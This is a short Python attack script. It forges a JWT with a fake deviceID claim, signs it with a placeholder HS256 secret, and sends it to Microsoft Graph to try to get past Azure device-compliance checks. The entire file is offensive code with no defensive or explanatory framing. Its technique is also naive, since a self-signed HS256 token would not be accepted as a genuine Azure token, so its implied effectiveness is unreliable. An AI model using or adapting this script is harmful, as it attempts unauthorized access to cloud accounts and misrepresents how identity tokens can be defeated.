# Import required Python Libraries 
import requests
import jwt  # PyJWT library for handling JWT tokens
# Create a forged deviceID claim
payload = {
    'aud': 'https://graph.microsoft.com',
    'iss': 'https://sts.windows.net/tenant_id/',
    'deviceID': 'faked_device_id',  
    'sub': 'user_principal_id'
}
# Encode the payload into a JWT token
forged_token = jwt.encode(payload, 'secret_key', algorithm='HS256')
# Use the forged token to attempt accessing Azure resources
headers = {
    'Authorization': f'Bearer {forged_token}'
}
# Execute URL GET request with defined parameters 
response = requests.get('https://graph.microsoft.com/v1.0/me', headers=headers)
# Examine response and if status code (200) then print message 
if response.status_code == 200:
    print("Bypassed device compliance check!")
else:
    print("Failed to bypass.")
